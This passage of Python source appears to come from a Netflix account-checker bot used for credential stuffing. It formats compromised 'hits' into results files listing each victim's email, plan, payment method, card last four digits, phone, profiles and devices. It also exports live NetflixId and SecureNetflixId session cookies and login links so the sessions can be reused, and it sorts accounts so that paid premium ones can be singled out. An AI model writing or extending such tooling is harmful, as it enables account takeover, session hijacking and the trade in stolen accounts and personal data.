    nid = cookies.get("NetflixId")
    if nid:
        lines.append("  • Cookie: NetflixId=%s" % nid)
    if links:
        lines.append("")
        lines.append("🔑 Login Links (token expires %s):"
                     % _fmt(capture.get("token_expires"), "today"))
        if links.get("login"):
            lines.append("  • Login Link: %s" % links["login"])
        if links.get("desktop"):
            lines.append("  • PC Login: %s" % links["desktop"])
        if links.get("phone"):
            lines.append("  • Phone Login: %s" % links["phone"])
        if links.get("tv"):
            lines.append("  • TV Login: %s" % links["tv"])
    else:
        lines.append("")
        lines.append("🔑 Login Links: ❌ token mint failed — %s"
                     % _fmt(capture.get("token_error"),
                            "no token returned"))
    # Hide missing fields entirely (no dash rows).
    lines = [ln for ln in lines
             if not ln.rstrip().endswith(": —")
             and ": — (" not in ln]
    return "\n".join(lines)



def format_hit_pipe(capture):
    """ONE horizontal line per hit for results FILES.

    email | 🇺🇸 Country (US) | Plan [..] | ... | Payment [..] |
    Cookie [NetflixId=..] | LoginLink [..] — full capture,
    pipe-separated, missing hidden. Chat keeps format_hit_block.
    """
    cap = capture or {}
    pay = cap.get("payment") or {}
    profiles = cap.get("profiles") or []
    devices = cap.get("devices") or []
    cookies = cap.get("cookies") or {}
    links = cap.get("links") or {}
    cc = cap.get("cc_list") or (
        ["%s-%s" % (pay.get("type") or "Card", pay["last4"])]
        if pay.get("last4") else [])
    rows = [
        ("Name", cap.get("account_name") or cap.get("name")),
        ("Status", cap.get("hold_status")
         or cap.get("membership_status")),
        ("Plan", cap.get("plan")),
        ("Price", cap.get("plan_price")),
        ("Quality", cap.get("quality") or cap.get("video_quality")),
        ("Streams", cap.get("max_streams")),
        ("MemberSince", cap.get("member_since")),
        ("NextBilling", cap.get("next_billing")),
        ("Expiry", cap.get("expiry") or cap.get("next_billing")),
        ("DaysLeft", classify.days_left(cap)),
        ("PaidThrough", cap.get("paid_through")
         or cap.get("last_payment")),
        ("AutoRenewal", cap.get("auto_renewal")),
        ("OnHold", cap.get("is_on_hold")
         if cap.get("is_on_hold") is not None
         else bool(cap.get("hold_status"))),
        ("Payment", _payment_label(cap)),
        ("PaymentIdentifier", _payment_identifier(cap)),
        ("Last4", pay.get("last4")),
        ("TotalCC", len(cc)),
        ("CC", ", ".join(cc) if cc else None),
        ("Phone", cap.get("phone")),
        ("EmailVerified", cap.get("email_verified")),
        ("AgeVerified", cap.get("age_verified")),
        ("ExtraMember", cap.get("extra_members")),
        ("Profiles", ", ".join(profiles) if profiles
         else cap.get("num_profiles")),
        ("Devices", ", ".join(
            str(d.get("name") or "?") for d in devices)
         if devices else None),
        ("Language", cap.get("language")),
        ("Household", cap.get("household")),
        ("FreeTrial", cap.get("free_trial")),
        ("CaptureFailed", cap.get("capture_failed") or None),
    ]
    segments = [str(cap.get("email") or "?")]
    if cap.get("country"):
        segments.append("Country [%s]"
                        % sc.country_label(cap.get("country")))
    segments += ["%s [%s]" % (label, sc._pipe_value(value))
                 for label, value in rows
                 if sc._pipe_value(value) is not None]
    if cookies.get("NetflixId"):
        segments.append("Cookie [NetflixId=%s]"
                        % cookies["NetflixId"])
    for key, label in (("login", "LoginLink"),
                       ("desktop", "PCLogin"),
                       ("phone", "PhoneLogin"),
                       ("tv", "TVLogin")):
        if links.get(key):
            segments.append("%s [%s]" % (label, links[key]))
    if links and sc._pipe_value(cap.get("token_expires")):
        segments.append("TokenExpires [%s]"
                        % sc._pipe_value(cap.get("token_expires")))
    return " | ".join(segments)


def categorize_hit(capture):
    """Category for one hit's capture: "former", "free", or "plan".

    - "former": membership ended (FORMER_MEMBER) — session alive
      but the subscription is over.
    - "free": free trial, or no paid plan readable.
    - "plan": an active paid plan (Premium / Standard / Basic /
      Mobile / ...).
    """
    cap = capture or {}
    status = str(cap.get("membership_status") or "").upper()
    if "FORMER" in status:
        return "former"
    if cap.get("free_trial") is True:
        return "free"
    if _plan_is_unknown(cap):
        return "free"
    return "plan"


CATEGORY_LABELS = {
    "former": "Former",
    "free": "Free",
    "plan": "With Plan",
}


def split_hits(hits):
    """Group hit dicts by category -> {"former": [...], ...}.

    Only non-empty categories are returned.
    """
    groups = {}
    for res in hits:
        cat = categorize_hit((res or {}).get("capture") or {})
        groups.setdefault(cat, []).append(res)
    return groups


def is_premium_hit(capture):
    cap = capture or {}
    return (categorize_hit(cap) == "plan"
            and not cap.get("hold_status")
            and not cap.get("is_on_hold"))


def render_results_file(hits, source_name):
    """The results .txt: header + one HIT block per hit.

    ``hits`` is the list of check_one result dicts (hit=True). The
    file mirrors the reference bot's layout (header, then HIT blocks
    with the full capture). No nftoken links are minted per hit —
    tokens are short-lived and minted on demand with /nftoken.
    """
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    all_hits = list(hits or [])
    hits = [r for r in all_hits
            if is_premium_hit((r or {}).get("capture") or {})]
    total = len(hits)
    out = [
        "Netflix Checker Results",
        "=" * 60,
        "Generated: %s" % now,
        "Source: %s" % (source_name or "upload"),
        "Alive hits: %d  Premium (paid active): %d  "
        "Free/former/on-hold excluded: %d"
        % (len(all_hits), total, len(all_hits) - total),
        "PREMIUM ONLY file — premium accounts below only.",
    ]
    _cap_failed = sum(
        1 for res in all_hits
        if (res.get("capture") or {}).get("capture_failed")
        or _capture_is_empty(res.get("capture") or {}))
    if _cap_failed:
        out.append(
            "Capture failed: %d (token minted, account pages "
            "unreachable — recheck after a cooldown, do not "
            "re-run the whole pack immediately)" % _cap_failed)
    out += [
        "=" * 60,
        "",
    ]
    for res in hits:
        # Horizontal: ONE pipe line per premium hit.
        out.append(format_hit_pipe(res.get("capture") or {}))
    text = "\n".join(out)
    # Safety net: strip any lone surrogates that slipped through a
    # value _fmt did not touch (profile names, cookie, links).
    return text.encode("utf-8", errors="replace").decode("utf-8")


def hit_category(res):
    """hit/free/on_hold/expired for one alive Netflix hit."""
    return classify.categorize(
        {"alive": True,
         "capture": (res or {}).get("capture") or {}})


def category_hits(hits, category):
    return [r for r in (hits or [])
            if hit_category(r) == category]


def free_hits(hits):
    """Alive free only (on-hold/expired have own files)."""
    return category_hits(hits, "free")


def render_category_file(hits, category, source_name=""):
    """Category file: pipe line per hit in category,
    separate from premium-active hits. No cookie values
    beyond the pipe capture's own fields."""
    title = {"free": "FREE", "on_hold": "ON-HOLD",
             "expired": "EXPIRED",
             "problem": "PROBLEM"}[category]
    picked = category_hits(hits, category)
    out = ["Netflix %s accounts" % title,
           "Source: %s" % (source_name or "upload"),
           "%s: %d (premium-active hits are in the "
           "separate hits file)" % (title, len(picked)), ""]
    for res in picked:
        out.append(format_hit_pipe(res.get("capture") or {}))
    text = "\n".join(out) + "\n"
    return text.encode("utf-8", errors="replace").decode("utf-8")


def render_free_file(hits, source_name=""):
    return render_category_file(hits, "free", source_name)


def render_cookies_file(hits):
    """The cookies .txt: one ``NetflixId=...`` line per hit.

    If SecureNetflixId is present it rides on the same line after a
    semicolon, so the session stays complete.
    """
    lines = []
    for res in hits:
        if not is_premium_hit((res or {}).get("capture") or {}):
            continue
        cookies = (res.get("capture") or {}).get("cookies") or {}
        nid = cookies.get("NetflixId")
        if not nid:
            continue
        line = "NetflixId=%s" % nid
        sid = cookies.get("SecureNetflixId")
        if sid:
            line += "; SecureNetflixId=%s" % sid
        lines.append(line)
    return "\n".join(lines) + ("\n" if lines else "")
